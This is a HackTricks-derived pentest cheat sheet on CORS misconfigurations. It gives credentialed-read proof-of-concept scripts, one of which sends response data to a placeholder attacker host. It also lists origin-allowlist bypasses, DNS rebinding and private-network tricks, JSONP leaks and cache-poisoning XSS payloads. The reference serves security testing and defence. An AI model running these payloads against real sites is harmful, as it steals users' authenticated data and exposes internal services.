# HackTricks - CORS Misconfigurations & Bypass (catalogue)
Source: https://hacktricks.wiki/en/pentesting-web/cors-bypass.html
Scraped: 2026-11-29 (distilled)

## Headers recap
- `ACAO` = which origin may read the response; can be an exact origin, `null`, or `*` (only `*` is a
  valid wildcard; `*.site.com` and space-lists are NOT supported). `ACAO: *` + `ACAC: true` is
  forbidden -> credentials NOT sent, usually non-exploitable.
- `ACAC: true` = browser forwards credentials (cookies, `Authorization`, TLS client cert) and lets
  the page read the response. **Prerequisite for most real attacks.**
- Preflight (`OPTIONS`) sent for non-simple requests (non-GET/HEAD/POST, custom headers, special
  content-type). Response must echo `Access-Control-Allow-Methods/Headers` + origin. Absence of a
  preflight does NOT remove the need for ACAO to read the response. CORS does NOT protect against CSRF.

## Origin-reflection PoC (credentialed read)
```
<script>
 var req=new XMLHttpRequest();
 req.open('get','https://example.com/details',true); req.withCredentials=true;
 req.onload=()=>location='/log?key='+req.responseText; req.send();
</script>
```

## null origin (sandboxed iframe, srcdoc variant)
```
<iframe sandbox="allow-scripts allow-top-navigation allow-forms" srcdoc="<script>
 var req=new XMLHttpRequest();
 req.open('get','https://example/details',true); req.withCredentials=true;
 req.onload=()=>location='https://attacker//log?key='+encodeURIComponent(req.responseText);
 req.send();</script>"></iframe>
```

## Allowlist / regex bypasses
- Trusted-string-in-attacker-host: `trusted.attacker.com`, `example.com.attacker.com`.
- Suffix/substring regex: `example.computer`, `attacker-example.com`, `examplecom` (unescaped `.`).
- **Underscore (Chrome/Firefox):** `Origin: https://target.application_.arbitrary.com` passes regexes
  that validate the host, and the browser still treats it as attacker-controlled.
- **Safari special chars:** `https://target.application}.arbitrary.com`, and
  `https://example.com.{.attacker.com/`, `...}.attacker.com/`, ```...`.attacker.com/```. Useful when
  the backend checks "starts with" / "contains" the trusted host but the browser's origin boundary is
  the attacker suffix. (See PortSwigger URL validation bypass cheat sheet.)
- **Subdomain takeover / XSS on a trusted subdomain:** if `*.requester.com` is trusted and any
  subdomain has XSS or is takeover-able, use it to make the credentialed cross-origin read.

## Private Network Access (PNA) / intranet
Modern: preflight carries `Access-Control-Request-Private-Network: true`; response must include
`Access-Control-Allow-Private-Network: true` for a public page to reach an internal host. Chrome's
PNA enforcement has been repeatedly on hold (test both spec flow and lax behavior). Bypass notes:
`0.0.0.0` reaches localhost on Linux/Mac (sometimes exempt from "local"); using a local endpoint's
PUBLIC IP can still be granted if sourced from the local network.

## DNS rebinding (SOP bypass when network-location is the trust)
First-then-second (attacker IP serves payload, later lookups -> internal/`0.0.0.0`/`127.0.0.1`),
multiple-A-records fast rebind (blackhole the first IP), DNS cache flooding via service worker. Works
over DoH too. Tools: Singularity of Origin, DNSrebinder, rebind.it. Rebind `127.0.0.1` (Windows) /
`0.0.0.0` (Linux); CNAME to internal hostnames for corporate zones (Firefox DoH fallback).

## XSSI / JSONP
SOP doesn't apply to `<script src>`. Dynamic JS / JSONP with cookie auth leaks data cross-site. Try
adding a `callback=` param -> server may return `Content-Type: application/javascript` (JSONP),
bypassing CORS entirely. Tool: kapytein/jsonp Burp plugin.

## Cache poisoning via CORS (Vary: Origin missing)
- **Client-side:** a page reflecting a custom header (`X-Custom-Header: <svg/onload=...>`) with no
  `Vary: Origin` -> make the victim send the header via CORS, the XSS response is cached, then renders
  on same-URL navigation.
- **Server-side:** reflecting Origin without stripping `\r` -> IE/Edge header injection (force
  `charset=UTF-7`) -> stored XSS via a poisoned shared cache.

## Tooling
Corsy (s0md3v), CORScanner (chenjj), CorsMe, theftfuzzer, Burp CORS scanner/bappstore.

## Prevention
Exact-origin allowlist; never reflect unvalidated; no `null`; TLS + auth on internal services;
validate Host; adopt PNA; CORS is not server-side auth.
```
